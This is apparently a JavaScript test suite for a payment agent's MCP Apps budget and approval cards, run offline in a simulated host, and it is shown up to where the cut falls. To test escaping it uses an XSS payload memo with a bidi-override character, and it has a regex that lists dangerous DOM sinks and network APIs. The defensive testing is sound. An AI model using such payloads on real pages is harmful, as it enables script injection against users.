// MCP Apps cards, preview set (LEEWAY_MCP_APPS=preview; src/budgetcard.js, src/sessionoffer.js, src/card.js,
// src/cardkit.js; docs/design/mcp-apps-cards.md § 10-13). Offline: test/fixtures/chain-stub.mjs answers RPC and APIs
// in-process and refuses every broadcast; the MCP client is the official SDK client over an in-memory transport; each
// card's static script runs in a simulated host (a fake DOM and a postMessage parent in a vm context).
// Covers: tool metadata (my_budget and list_sessions link ui://leeway/budget-card with the spec's nested key only, stay
// model-only; the set of tools an app view may call is unchanged; no tool added; `on` is unchanged); both resources
// (mime type, static bytes, hash-pinned CSP, no remote URL, font or stylesheet, empty CSP domain lists); the budget
// card data (same numbers as my_budget's JSON, sessions, recent spends, the ledger check, gated by the tools the agent
// may call) and its text line for hosts without MCP Apps; the budget view (handshake, render, theme from the host,
// fallback from the result text, bars bounded, nothing sent but the handshake and its size, no buttons, no links);
// approval card states (pending, approved, not usable, used, denied, expired decided and undecided) and budget left;
// the session offer (built from the verified ledger like `session suggest`, only for the request's own merchant and
// agent, only while pending, only with preview; a forged command shows nothing); escaping of every untrusted field
// (merchant, memo, summary, session merchants) in the data and both views; no tool approves or starts a session,
// called with the request id; the ledger check turns red when the ledger stops verifying.
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import vm from 'node:vm';
import crypto from 'node:crypto';
import { spawnSync } from 'node:child_process';
import { fileURLToPath, pathToFileURL } from 'node:url';
import { generatePrivateKey } from 'viem/accounts';
import { Client } from '@modelcontextprotocol/sdk/client/index.js';
import { InMemoryTransport } from '@modelcontextprotocol/sdk/inMemory.js';

const SRC = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '../src');
const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'leeway-mcpapps-ui-'));
process.chdir(dir); // a tool that writes a file gets the scratch directory, never the checkout
for (const k of Object.keys(process.env)) if (/^LEEWAY_/.test(k)) delete process.env[k];
Object.assign(process.env, {
  LEEWAY_CONFIG: 'none', LEEWAY_LEDGER: path.join(dir, 'ledger.json'), LEEWAY_LEDGER_LOG: path.join(dir, 'ledger.jsonl'), LEEWAY_GRANTS: path.join(dir, 'grants.json'), LEEWAY_SESSIONS: path.join(dir, 'sessions.json'), LEEWAY_APPROVALS: path.join(dir, 'approvals.json'), LEEWAY_INTENTS: path.join(dir, 'intents.json'),
  LEEWAY_OWNER_KEY_FILE: path.join(dir, 'owner-key.json'), LEEWAY_OWNER_PUBKEY: '', LEEWAY_PASSKEYS: path.join(dir, 'passkeys.json'), LEEWAY_IDEMPOTENCY: path.join(dir, 'idem'), LEEWAY_RADAR: 'off',
  LEEWAY_DAILY_LIMIT_USD: '50', LEEWAY_PER_TX_LIMIT_USD: '25', LEEWAY_HARD_CAP_USD: '500', LEEWAY_MICRO_ALLOWANCE_USD: '0.01', LEEWAY_MAX_TX_PER_HOUR: '1000', LEEWAY_MAX_MICRO_PER_HOUR: '1000', LEEWAY_GRANT_MAX_USD: '5',
  LEEWAY_ALLOWLIST: '', LEEWAY_DENYLIST: '', LEEWAY_COUNTERPARTY_LIMITS: '', LEEWAY_TELEGRAM_BOT_TOKEN: '', LEEWAY_TELEGRAM_CHAT_ID: '', LEEWAY_APPROVAL_WEBHOOK: '',
  LEEWAY_AGENT_KEY: generatePrivateKey(), LEEWAY_AGENT_KEY_FILE: path.join(dir, 'none.json'), LEEWAY_EXECUTION: 'on', LEEWAY_EXECUTION_CHAINS: 'base-sepolia', LEEWAY_ACCOUNT: 'eoa',
  LEEWAY_DECISION_SECRET_FILE: path.join(dir, 'decision-link.key'), LEEWAY_PROFILE: 'full', LEEWAY_MCP_APPS: 'preview',
});

let failed = 0, passed = 0;
const check = (name, cond, extra = '') => { console.log(`${cond ? '✓' : '✕'} ${name}${extra ? `  · ${extra}` : ''}`); if (cond) passed++; else failed++; };
const same = (a, b) => JSON.stringify(a) === JSON.stringify(b);

await import('./fixtures/chain-stub.mjs'); // replaces globalThis.fetch: RPC and APIs answered locally, broadcasts refused
const owner = await import('../src/owner.js');
const PASS = 'owner-passphrase-for-ui-tests-42';
owner.initOwnerKey(PASS, process.env.LEEWAY_OWNER_KEY_FILE);
const KEY = owner.unlockOwnerKey(PASS);
const P = await import('../src/policy.js');
const { createApproval, getApproval, agentApprovalView, decisionPayload } = await import('../src/approvals.js');
const card = await import('../src/card.js');
const { CARD_URI, CARD_META_KEY, READ_BACK, CARD_TOOLS, cardParts, approvalCard, uiToolMeta } = card;
const budget = await import('../src/budgetcard.js');
const { BUDGET_URI, BUDGET_META_KEY, BUDGET_TOOLS, BUDGET_CSP, budgetHtml, budgetParts, budgetCard, budgetText } = budget;
const { sessionOfferFor, _forgetSessionOffer } = await import('../src/sessionoffer.js');
const { sessionStartCommand } = await import('../src/sessionsuggest.js');
const { createServer } = await import('../src/tools.js');
const { ALL_TOOLS } = await import('../src/profiles.js');

const connect = async (env = 'preview', opts = {}) => {
  const before = process.env.LEEWAY_MCP_APPS;
  process.env.LEEWAY_MCP_APPS = env;
  const server = createServer(opts);
  process.env.LEEWAY_MCP_APPS = before;
  const [a, b] = InMemoryTransport.createLinkedPair();
  const client = new Client({ name: 'leeway-mcp-apps-ui-test', version: '0.0.1' });
  await Promise.all([server.connect(a), client.connect(b)]);
  return client;
};
const textOf = (r) => r.content?.[0]?.text ?? '';

/* ================= the ledger: owner-approved x402 payments, a session, spends with hostile memos ================= */
const HOUR = 3600_000, NOW = Date.now();
const at = (hAgo) => NOW - hAgo * HOUR;
const MERCHANT = 'api.data-vendor.example';
let n = 0;
const nextId = () => `A${String(++n).padStart(9, '0')}`;
function ownerApproved(host, usd, when, url = `https://${host}/q`) {
  const id = nextId();
  const cp = P.normCounterparty(new URL(url).host), key = P.sessionHostOf(url);
  const useBy = new Date(when + 15 * 60_000).toISOString();
  P.recordEvent('approval_requested', { approval: id, counterparty: cp, usd }, when);
  P.recordApprovalDecision({ approval: id, paramsHash: 'h', decision: 'approve', useBy, proof: owner.proofFor(KEY, decisionPayload(id, 'h', useBy)), counterparty: cp, sessionHost: key }, when);
  P.record({ valueUsd: usd, counterparty: cp, memo: `x402 ${cp} paid`, approval: id, approvedBy: id, policy: { action: { type: 'x402' } }, meta: { tool: 'x402', chain: 'base-sepolia', asset: 'USDC', urlKey: P.urlKeyOf(url), pathKey: P.pathKeyOf(url), sessionHost: key }, now: when });
}
ownerApproved(MERCHANT, 0.05, at(30));
ownerApproved(MERCHANT, 0.05, at(29.5), `https://${MERCHANT}/r`);
ownerApproved(MERCHANT, 0.08, at(29), `https://${MERCHANT}/s`);
ownerApproved(MERCHANT, 0.05, at(28.5), `https://${MERCHANT}/t`);
const EVIL_MEMO = 'paid <img src=x onerror=alert(1)></script><script>alert(2)</script>‮gnp.exe​';
P.record({ valueUsd: 1.25, counterparty: '0x1212121212121212121212121212121212121212', memo: EVIL_MEMO, policy: { action: { type: 'tx' } }, meta: { tool: 'tx', chain: 'base-sepolia' }, now: NOW - 60_000 });
P.record({ valueUsd: 0.75, counterparty: '0x3434343434343434343434343434343434343434', memo: 'plain spend', policy: { action: { type: 'tx' } }, meta: { tool: 'tx', chain: 'base-sepolia' }, now: NOW - 30_000 });
const session = P.createSession({ merchants: ['api.other-vendor.example'], budgetUsd: 2, perPaymentUsd: 0.5, hours: 4, maxPayments: 5, signer: KEY });
check('fixture: an owner-signed session for another merchant is active', session.status === 'active', session.id);

/* ================= tool metadata ================= */
const offC = await connect('off');
const onC = await connect('on');
const pvC = await connect('preview');
const toolsOff = (await offC.listTools()).tools, toolsOn = (await onC.listTools()).tools, toolsPv = (await pvC.listTools()).tools;
{
  const by = Object.fromEntries(toolsPv.map((t) => [t.name, t]));
  check('preview: the same tools as off, in the same order (no tool added, none removed)', same(toolsPv.map((t) => t.name), toolsOff.map((t) => t.name)) && toolsPv.length === ALL_TOOLS.length, `${toolsPv.length} tools`);
  check('preview: descriptions, schemas and annotations unchanged', toolsPv.every((t, i) => t.description === toolsOff[i].description && same(t.inputSchema, toolsOff[i].inputSchema) && same(t.annotations, toolsOff[i].annotations)));
  check('preview: my_budget and list_sessions link ui://leeway/budget-card through _meta.ui.resourceUri', BUDGET_TOOLS.every((n) => by[n]._meta?.ui?.resourceUri === BUDGET_URI));
  check('preview: the budget tools use the spec\'s nested key only (no deprecated flat ui/resourceUri)', BUDGET_TOOLS.every((n) => !('ui/resourceUri' in by[n]._meta)));
  check('preview: the budget tools stay model-only (the budget card calls no tool)', BUDGET_TOOLS.every((n) => same(by[n]._meta.ui.visibility, ['model'])) && BUDGET_TOOLS.every((n) => by[n].annotations?.readOnlyHint === true));
  const appCallable = toolsPv.filter((t) => (t._meta?.ui?.visibility ?? ['model', 'app']).includes('app')).map((t) => t.name).sort();
  check('preview: the tools an app view may call are still exactly approval_status and intent_status', same(appCallable, Object.keys(READ_BACK).sort()), appCallable.join(','));
  check('preview: the approval card tools still link the approval card', toolsPv.filter((t) => CARD_TOOLS.includes(t.name)).every((t) => t._meta.ui.resourceUri === CARD_URI));
  check('preview: no other tool links a view', toolsPv.filter((t) => !CARD_TOOLS.includes(t.name) && !BUDGET_TOOLS.includes(t.name)).every((t) => !t._meta?.ui?.resourceUri));
  const byOn = Object.fromEntries(toolsOn.map((t) => [t.name, t]));
  check('on (the released card): the budget tools link nothing, exactly as before', BUDGET_TOOLS.every((n) => !byOn[n]._meta?.ui?.resourceUri && same(byOn[n]._meta.ui, { visibility: ['model'] })));
  check('uiToolMeta: the budget link only with preview', !uiToolMeta('my_budget', {}, { preview: false }).ui.resourceUri && uiToolMeta('my_budget', {}, { preview: true }).ui.resourceUri === BUDGET_URI);
  check('no tool name approves, denies, decides, votes or starts a session', toolsPv.every((t) => !/(^|_)(approve|deny|decide|vote|sign_off|start|create|extend)(_|$)/.test(t.name)), toolsPv.map((t) => t.name).filter((x) => /approve|deny|decide|start|create/.test(x)).join(','));
}

/* ================= resources ================= */
{
  const listed = (await pvC.listResources()).resources;
  const b = listed.find((r) => r.uri === BUDGET_URI), a = listed.find((r) => r.uri === CARD_URI);
  check('preview: both views are listed with mimeType text/html;profile=mcp-app', b?.mimeType === 'text/html;profile=mcp-app' && a?.mimeType === 'text/html;profile=mcp-app');
  check('on: the budget view is not listed and cannot be read', !(await onC.listResources()).resources.some((r) => r.uri === BUDGET_URI) && await onC.readResource({ uri: BUDGET_URI }).then(() => false, () => true));
  const read = (await pvC.readResource({ uri: BUDGET_URI })).contents;
  check('resources/read: one static HTML document, the same bytes every time', read.length === 1 && read[0].text === budgetHtml() && (await pvC.readResource({ uri: BUDGET_URI })).contents[0].text === budgetHtml() && /^<!doctype html>/i.test(read[0].text));
  check('resource _meta.ui: every CSP domain list empty, no permissions, no sandbox domain', same(read[0]._meta?.ui?.csp, { connectDomains: [], resourceDomains: [], frameDomains: [], baseUriDomains: [] }) && !read[0]._meta.ui.permissions && !read[0]._meta.ui.domain && same(b._meta?.ui, read[0]._meta.ui));
  for (const [label, html, parts] of [['budget card', budgetHtml(), budgetParts()], ['approval card', card.cardHtml(), cardParts()]]) {
    const csp = /<meta http-equiv="Content-Security-Policy" content="([^"]+)">/.exec(html)?.[1] ?? '';
    const dirs = Object.fromEntries(csp.split(';').map((d) => d.trim().split(/\s+/)).map(([k, ...v]) => [k, v]));
    const h = (s) => `'sha256-${crypto.createHash('sha256').update(s, 'utf8').digest('base64')}'`;
    check(`${label}: CSP pins the one inline script and style by SHA-256, everything else 'none'`, same(dirs['script-src'], [h(parts.script)]) && same(dirs['style-src'], [h(parts.style)]) && ['default-src', 'connect-src', 'frame-src', 'child-src', 'worker-src', 'object-src', 'img-src', 'font-src', 'media-src', 'base-uri', 'form-action'].every((k) => same(dirs[k], ["'none'"])) && !/unsafe-|\*|https?:|data:|blob:/.test(csp));
    check(`${label}: no remote resource (no URL, @import, @font-face, url(), link, img, iframe, form)`, !/https?:\/\//.test(html.replace(/https:\\\/\\\/t\\\.me/, '')) && !/@import|@font-face|url\(|<link\b|<img|<iframe|<form|<object|<embed|<base\b|<a\s/i.test(html) && (html.match(/<script/g) || []).length === 1);
    check(`${label}: brand look without fetching fonts (Instrument Sans / JetBrains Mono, then system fonts)`, /"Instrument Sans",ui-sans-serif,system-ui/.test(parts.style) && /"JetBrains Mono",ui-monospace/.test(parts.style) && /#07070b/.test(parts.style) && /#fff2c4 0%,#e7b94f 48%,#8a5a17 100%/.test(parts.style) && /\.card\.light\{/.test(parts.style));
    check(`${label}: no dangerous DOM sinks, storage or network in the script`, !/innerHTML|outerHTML|insertAdjacentHTML|document\.write|\beval\(|new Function|setAttribute\(['"]on|setAttribute\(['"](style|href|src)|\.src\s*=|\.href\s*=|location|localStorage|sessionStorage|indexedDB|fetch\(|XMLHttpRequest|WebSocket|EventSource|sendBeacon|importScripts/.test(parts.script));
  }
  check('budget card: the CSP export matches the page', budgetHtml().includes(BUDGET_CSP));
  const bs = budgetParts().script;
  check('budget card script: no tools/call, no ui/open-link, no ui/message, no ui/update-model-context, no ui/download-file', !/tools\/call|open-link|openExternal|ui\/message|update-model-context|download-file|sampling/.test(bs));
}

/* ================= the budget card data ================= */
let bmeta, bres;
{
  bres = await pvC.callTool({ name: 'my_budget', arguments: {} });
  const out = JSON.parse(textOf(bres));
  bmeta = bres._meta?.[BUDGET_META_KEY];
  const offR = await offC.callTool({ name: 'my_budget', arguments: {} });
  check('my_budget (preview): the JSON text is exactly what it is with the card off', textOf(offR) === textOf(bres) && offR.content.length === 1);
  check('my_budget (preview): the card data rides in result _meta under icu.leeway/budget-card', bmeta?.v === 1 && bmeta.type === 'budget' && bmeta.source === 'my_budget');
  check('the card shows the same numbers as the tool: spent, limit, left, effective left, per-tx, hard cap', bmeta.today.spent_usd === out.spentTodayUsd && bmeta.today.limit_usd === out.dailyLimitUsd && bmeta.today.remaining_usd === out.remainingTodayUsd && bmeta.effective_remaining_usd === out.effectiveRemainingUsd && bmeta.per_tx_usd === out.perTxLimitUsd && bmeta.hard_cap_usd === out.hardCapUsd, JSON.stringify(bmeta.today));
  check('today\'s spends are counted (1.25 + 0.75 = 2.00 of 50)', bmeta.today.spent_usd === 2 && bmeta.today.limit_usd === 50);
  check('the active session is shown with what it has left and when it ends', bmeta.sessions.length === 1 && bmeta.sessions[0].id === session.id && same(bmeta.sessions[0].merchants, ['api.other-vendor.example']) && bmeta.sessions[0].remaining_usd === 2 && bmeta.sessions[0].payments_left === 5 && Date.parse(bmeta.sessions[0].expires_at) > NOW);
  check('the recent spends are newest first, at most 5, with what let each through', Array.isArray(bmeta.recent) && bmeta.recent.length === 5 && bmeta.recent[0].memo === 'plain spend' && bmeta.recent[0].via === 'policy' && bmeta.recent.some((r) => r.via === 'owner'));
  const evilRow = bmeta.recent.find((r) => r.usd === 1.25);
  check('a hostile memo is cleaned (bidi override and zero-width gone) and bounded, but stays text', evilRow && !/[​-‏‪-‮⁦-⁩]/.test(evilRow.memo) && evilRow.memo.includes('<img src=x onerror=alert(1)>') && evilRow.memo.length <= 80, JSON.stringify(evilRow?.memo));
  check('the ledger check: intact, with the entry count and a short head', bmeta.ledger?.ok === true && bmeta.ledger.entries > 10 && /^[0-9a-f]{12}$/.test(bmeta.ledger.head), JSON.stringify(bmeta.ledger));
  check('single-agent mode: no agent name and no separate treasury line', bmeta.agent === null && bmeta.treasury === null);
  check('hosts without MCP Apps: a second text item with the same numbers (budgetText)', bres.content.length === 2 && bres.content[1].type === 'text' && bres.content[1].text === budgetText(bmeta) && /\$2\.00 of \$50\.00 spent today, \$48\.00 left/.test(bres.content[1].text) && /Ledger intact: hash chain verified/.test(bres.content[1].text) && new RegExp(`Session ${session.id}`).test(bres.content[1].text), bres.content[1]?.text);
  check('the card data carries no secret and no owner setup (no key, passphrase, file path or proof)', ![PASS, dir, process.env.LEEWAY_AGENT_KEY, 'proof', 'owner-key'].some((s) => JSON.stringify(bmeta).includes(s)));
  const ls = await pvC.callTool({ name: 'list_sessions', arguments: {} });
  const lm = ls._meta?.[BUDGET_META_KEY];
  check('list_sessions (preview): the same card, source list_sessions, sessions and the ended list', lm?.source === 'list_sessions' && lm.sessions.length === 1 && Array.isArray(lm.ended) && ls.content.length === 2 && textOf(ls) === textOf(await offC.callTool({ name: 'list_sessions', arguments: {} })));
  const onR = await onC.callTool({ name: 'my_budget', arguments: {} });
  check('on: my_budget results are unchanged (no card data, one text item)', !onR._meta?.[BUDGET_META_KEY] && onR.content.length === 1);
  // an agent whose tools do not include spending_report or verify_ledger gets neither through the card
  const narrow = await connect('preview', { tools: ['my_budget', 'list_sessions'] });
  const nm = (await narrow.callTool({ name: 'my_budget', arguments: {} }))._meta?.[BUDGET_META_KEY];
  check('gated: without spending_report no recent spends, without verify_ledger no ledger line', nm && nm.recent === null && nm.ledger === null && nm.today.spent_usd === 2);
  check('budgetCard never throws on odd input and the card never breaks a result', budget.withBudgetCard('my_budget', { content: [{ type: 'text', text: 'not json' }] }).content[0].text === 'not json' && budget.withBudgetCard('my_budget', { isError: true, content: [] }).isError === true);
}

/* ================= a simulated host ================= */
class El {
  constructor(tag) { this.tagName = String(tag).toUpperCase(); this.children = []; this._text = ''; this.className = ''; this.attrs = {}; this.listeners = {}; }
  set textContent(v) { this.children = []; this._text = String(v); }
  get textContent() { return this._text + this.children.map((c) => c.textContent).join(''); }
  appendChild(c) { if (!(c instanceof El)) throw new Error('appendChild of a non-element'); this.children.push(c); return c; }
  replaceChildren(...cs) { this.children = cs; this._text = ''; }
  setAttribute(k, v) { this.attrs[String(k).toLowerCase()] = String(v); }
  addEventListener(t, fn) { (this.listeners[t] ||= []).push(fn); }
  click() { for (const fn of this.listeners.click || []) fn({ type: 'click' }); }
  set innerHTML(_) { throw new Error('innerHTML is never used'); }
  get innerHTML() { throw new Error('innerHTML is never read'); }
  insertAdjacentHTML() { throw new Error('insertAdjacentHTML is never used'); }
}
const esc = (s) => String(s).replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;').replace(/"/g, '&quot;');
const serialize = (e) => `<${e.tagName.toLowerCase()}${e.className ? ` class="${esc(e.className)}"` : ''}${Object.entries(e.attrs).map(([k, v]) => ` ${k}="${esc(v)}"`).join('')}>${esc(e._text)}${e.children.map(serialize).join('')}</${e.tagName.toLowerCase()}>`;
const walk = (e, f) => { f(e); e.children.forEach((c) => walk(c, f)); };
const flush = () => new Promise((r) => setImmediate(r));
const TAGS = new Set(['MAIN', 'DIV', 'SPAN', 'P', 'H1', 'H2', 'DL', 'DT', 'DD', 'UL', 'LI', 'CODE', 'BUTTON']);
const sent = new Set();
const HOST = { protocolVersion: '2026-01-26', hostCapabilities: { serverTools: {}, openLinks: {} }, hostInfo: { name: 'sim-host', version: '1' } };

async function loadView(script, { init = HOST } = {}) {
  const outbox = [], timers = [], listeners = {};
  const parent = { postMessage: (msg, origin) => { const m = JSON.parse(JSON.stringify(msg)); m.__origin = origin; outbox.push(m); if (m.method) sent.add(m.method === 'tools/call' ? `tools/call:${m.params?.name}` : m.method); } };
  const root = new El('main');
  root.className = 'card';
  const sandbox = {
    document: { getElementById: (id) => (id === 'root' ? root : null), createElement: (t) => new El(t), documentElement: { scrollHeight: 380, scrollWidth: 600 } },
    setTimeout: (fn, ms) => { timers.push({ fn, ms, live: true }); return timers.length; },
    clearTimeout: (id) => { if (id && timers[id - 1]) timers[id - 1].live = false; },
    console,
  };
  sandbox.window = sandbox;
  sandbox.parent = parent;
  sandbox.addEventListener = (t, fn) => { listeners[t] = fn; };
  vm.createContext(sandbox);
  vm.runInContext(script, sandbox);
  const deliver = async (data, source = parent) => { listeners.message({ source, data }); await flush(); await flush(); };
  const reqs = (method) => outbox.filter((m) => m.method === method && m.id !== undefined);
  const view = { outbox, timers, root, deliver, reqs, html: () => serialize(root), text: () => root.textContent, buttons: () => { const b = []; walk(root, (e) => { if (e.tagName === 'BUTTON') b.push(e); }); return b; }, byClass: (c) => { const r = []; walk(root, (e) => { if (e.className.split(' ').includes(c)) r.push(e); }); return r; } };
  const initReq = outbox.find((m) => m.method === 'ui/initialize');
  if (init) await deliver({ jsonrpc: '2.0', id: initReq.id, result: init });
  return { ...view, initReq };
}
const toolResult = (result) => ({ jsonrpc: '2.0', method: 'ui/notifications/tool-result', params: result });
const shapeOk = (v) => { let ok = true; walk(v.root, (e) => { if (!TAGS.has(e.tagName) || Object.keys(e.attrs).some((k) => !['type', 'title', 'dir'].includes(k)) || (e.attrs.dir && e.attrs.dir !== 'auto')) ok = false; }); return ok; };

/* ================= the budget view ================= */
{
  const v = await loadView(budgetParts().script);
  check('budget view: ui/initialize with protocol 2026-01-26, its own app name, inline only', v.initReq.params.protocolVersion === '2026-01-26' && v.initReq.params.appInfo?.name === 'leeway-budget-card' && same(v.initReq.params.appCapabilities, { availableDisplayModes: ['inline'] }));
  check('budget view: initialized and its size are sent after the host answers', v.outbox.some((m) => m.method === 'ui/notifications/initialized') && v.outbox.some((m) => m.method === 'ui/notifications/size-changed'));
  check('budget view: dark by default (no theme from the host)', v.root.className === 'card');
  await v.deliver(toolResult({ content: bres.content, _meta: bres._meta }));
  const t = v.text();
  check('budget view renders: left to spend, spent of limit, limits, this hour', /\$48\.00left to spend today/.test(t) && /\$2\.00 of \$50\.00 spent/.test(t) && /Per transaction\$25\.00/.test(t) && /Hard cap\$500\.00/.test(t) && /This hour/.test(t), t.slice(0, 300));
  check('budget view renders the session: merchant, left of total, per payment, payments left, end time', /api\.other-vendor\.example\$2\.00 of \$2\.00 left/.test(t) && /at most \$0\.50 per payment · 5 of 5 payments left · ends in /.test(t));
  check('budget view renders recent spends with what let them through, and the ledger check', /Recent spends/.test(t) && /plain spend/.test(t) && /owner approved/.test(t) && /✓ Ledger intact/.test(t) && /hash chain verified, \d+ entries, head [0-9a-f]{12}/.test(t));
  const html = v.html();
  check('budget view: the hostile memo is text, never markup', html.includes('&lt;img src=x onerror=alert(1)&gt;&lt;/script&gt;&lt;script&gt;alert(2)&lt;/script&gt;') && !/<img|<script/i.test(html));
  check('budget view: only fixed element types, no links, no attribute but dir="auto"', shapeOk(v));
  check('budget view: no button at all (it is read-only)', v.buttons().length === 0);
  check('budget view: says only the owner changes limits or sessions', /Read-only\. Only the owner changes limits or starts and ends sessions/.test(t));
  const fills = v.byClass('fill').map((e) => e.className);
  check('budget view: bars use the 5 % step classes only (no inline style)', fills.length >= 2 && fills.every((c) => /^fill p([0-9]|1[0-9]|20)( hot| over)?$/.test(c)), fills.join('|'));
  // the model (through the host) tries to call into the view
  await v.deliver({ jsonrpc: '2.0', id: 700, method: 'tools/call', params: { name: 'approve', arguments: {} } });
  await v.deliver({ jsonrpc: '2.0', id: 701, method: 'tools/list', params: {} });
  check('budget view: host tools/call and tools/list into it are "method not found"', v.outbox.find((m) => m.id === 700)?.error?.code === -32601 && v.outbox.find((m) => m.id === 701)?.error?.code === -32601);
  await v.deliver(toolResult({ content: [{ type: 'text', text: '{}' }], _meta: { [BUDGET_META_KEY]: { ...bmeta, today: { spent_usd: 1, limit_usd: 1, remaining_usd: 0 } } } }), { postMessage() {} });
  check('budget view: a message from another window is ignored', /\$48\.00left/.test(v.text()));
  // theme: the host's context, then a change
  await v.deliver({ jsonrpc: '2.0', method: 'ui/notifications/host-context-changed', params: { theme: 'light' } });
  check('budget view: host-context-changed theme light gives the light variant', v.root.className === 'card light');
  await v.deliver({ jsonrpc: '2.0', method: 'ui/notifications/host-context-changed', params: { theme: 'neon"><script>' } });
  check('budget view: an unknown theme value is ignored', v.root.className === 'card light');
  await v.deliver({ jsonrpc: '2.0', method: 'ui/notifications/host-context-changed', params: { theme: 'dark' } });
  check('budget view: back to dark', v.root.className === 'card');
  const vl = await loadView(budgetParts().script, { init: { ...HOST, hostContext: { theme: 'light', displayMode: 'inline' } } });
  check('budget view: hostContext.theme light in ui/initialize gives the light variant', vl.root.className === 'card light');
  // bars stay bounded whatever the numbers
  const vb = await loadView(budgetParts().script);
  await vb.deliver(toolResult({ content: [{ type: 'text', text: '{}' }], _meta: { [BUDGET_META_KEY]: { ...bmeta, today: { spent_usd: 900, limit_usd: 50, remaining_usd: -850 }, sessions: [{ id: 'S1', merchants: ['<b>x</b>'], total_usd: -1, remaining_usd: 1e308, per_payment_usd: NaN }], recent: [{ at: 'not a date', usd: null, counterparty: '‮evil', via: 'nonsense' }], ledger: { ok: false, rewound: true } } } }));
  const fb = vb.byClass('fill').map((e) => e.className);
  check('budget view: overspent and nonsense numbers still give a bounded bar class (p20 over, p0)', fb.every((c) => /^fill p([0-9]|1[0-9]|20)( hot| over)?$/.test(c)) && fb.includes('fill p20 over'), fb.join('|'));
  check('budget view: a failed ledger check is shown in red with what it means', /✕ Ledger check failed/.test(vb.text()) && /went backwards/.test(vb.text()) && vb.byClass('badc').length === 1);
  check('budget view: unknown via falls back to "within policy", a bad time to --:--, markup stays text', /within policy/.test(vb.text()) && /--:--/.test(vb.text()) && vb.html().includes('&lt;b&gt;x&lt;/b&gt;'));
  // a host that drops result _meta: the numbers come from the tool's JSON text
  const vf = await loadView(budgetParts().script);
  await vf.deliver(toolResult({ content: [{ type: 'text', text: textOf(bres) }] }));
  check('budget view without _meta: the same headline numbers from the my_budget JSON text', /\$48\.00left to spend today/.test(vf.text()) && /\$2\.00 of \$50\.00 spent/.test(vf.text()) && new RegExp(session.id).test(vf.text()));
  const vs = await loadView(budgetParts().script);
  await vs.deliver(toolResult({ content: [{ type: 'text', text: JSON.stringify({ sessions: [{ id: 'S9', status: 'active', merchants: ['api.x.example'], maxUsdTotal: 1, remainingUsd: 0.25, maxUsdPerPayment: 0.1, payments: 3, paymentsLeft: 2, maxPayments: 5, expiresAt: new Date(NOW + HOUR).toISOString() }, { id: 'S8', status: 'ended', merchants: ['old.example'] }], ledger: { rewound: true } }) }] }));
  check('budget view without _meta (list_sessions text): active sessions only, and a rewound ledger is flagged', /api\.x\.example\$0\.25 of \$1\.00 left/.test(vs.text()) && !/old\.example/.test(vs.text()) && /Ledger check failed/.test(vs.text()));
  await v.deliver({ jsonrpc: '2.0', id: 702, method: 'ui/resource-teardown', params: {} });
  check('budget view: teardown is answered', same(v.outbox.find((m) => m.id === 702)?.result, {}));
}

/* ================= approval card: states ================= */
const ID = '0123456789ABCDEF';
const base = { id: ID, kind: 'x402', summary: 'Pay 0.06 USDC to api.data-vendor.example', value_usd: 0.06, reasons: ['above the micro-allowance'], counterparty: MERCHANT, created_at: new Date(NOW).toISOString(), expires_at: new Date(NOW + 10 * 60_000).toISOString(), details: { out: [{ amount: '0.06', symbol: 'USDC', value_usd: 0.06 }], in: [{ amount: '1', symbol: 'report', value_usd: null }], risk: 'low: known merchant' } };
const vis = new Set(['approval_status', 'my_budget']);
{
  const m = (o) => approvalCard({ ...base, ...o }, { visible: vis });
  check('status mapping: used (agent view of an approved, used request) reads used, not unknown', m({ status: 'used', used: true, decided_by: 'owner-key' }).status === 'used' && m({ status: 'used' }).used === true);
  const nu = m({ status: 'approved (unsigned: no valid owner signature, not usable)', decided_by: 'cli' });
  check('status mapping: "approved (unsigned ...)" reads approved, with not_usable kept', nu.status === 'approved' && /not usable/.test(nu.not_usable));
  check('status mapping: any other text reads unknown', m({ status: 'approved<script>' }).status === 'unknown');
  const cases = [
    ['pending', {}, 'Owner approval needed', ['done', 'now', 'todo', 'todo'], 'Owner decides'],
    ['approved', { decided_by: 'owner-key' }, 'Approved by the owner', ['done', 'done', 'now', 'todo'], 'Approved'],
    ['used', { used: true, decided_by: 'owner-key' }, 'Approved and used', ['done', 'done', 'done', 'done'], 'Used'],
    ['denied', { decided_by: 'telegram:owner' }, 'Denied by the owner', ['done', 'bad'], 'Denied'],
    ['expired', {}, 'Expired', ['done', 'bad'], 'Expired undecided'],
    ['expired', { decided_by: 'owner-key' }, 'Expired', ['done', 'done', 'done', 'bad'], 'Expired unused'],
  ];
  for (const [status, extra, title, stepStates, label] of cases) {
    const v = await loadView(cardParts().script);
    await v.deliver(toolResult({ content: [{ type: 'text', text: '{}' }], _meta: { [CARD_META_KEY]: m({ status, ...extra }) } }));
    const steps = v.byClass('step').map((e) => e.className.replace('step ', ''));
    check(`approval card ${status}${extra.decided_by ? ' (decided)' : ''}: title "${title}", steps ${stepStates.join('/')}`, v.text().includes(title) && same(steps, stepStates) && v.text().includes(label), `${steps.join('/')} · ${v.text().slice(0, 80)}`);
  }
  // an approval settled unused (approvals.js voidApproval, 1.11): status expired with `voided`; the card says Voided and why
  const voidedAt = new Date(NOW + 5 * 60_000).toISOString();
  const vd = m({ status: 'expired', decided_by: 'owner-key', voided: { at: voidedAt, reason: 'stale pins' } });
  check('approval card data: a voided approval keeps status expired and carries the void (reason, time)', vd.status === 'expired' && vd.voided?.reason === 'stale pins' && vd.voided?.at === voidedAt, JSON.stringify(vd.voided));
  check('approval card data: a void on any other status is not carried', !('voided' in m({ status: 'approved', decided_by: 'owner-key', voided: { reason: 'stale pins' } })) && !('voided' in m({ status: 'expired', decided_by: 'owner-key' })));
  {
    const vv = await loadView(cardParts().script);
    await vv.deliver(toolResult({ content: [{ type: 'text', text: '{}' }], _meta: { [CARD_META_KEY]: vd } }));
    const st = vv.byClass('step').map((e) => e.className.replace('step ', ''));
    const t = vv.text();
    check('approval card voided: title "Voided" (before the amount), steps done/done/done/bad ending "Voided", never "Expired unused"', /Voided\$0\.06/.test(t) && same(st, ['done', 'done', 'done', 'bad']) && vv.byClass('step').at(-1)?.textContent.includes('Voided') && !t.includes('Expired unused'), `${st.join('/')} · ${t.slice(0, 120)}`);
    check('approval card voided: the reason row (stale pins, settled unused)', /Voidedrefused for other pins than it was asked against \(stale pins\), settled unused: it is never used/.test(t), t.slice(0, 600));
    // 1.12: settled because a payment moved the pins it was asked against (approvals.js voidMovedPins)
    const vm = await loadView(cardParts().script);
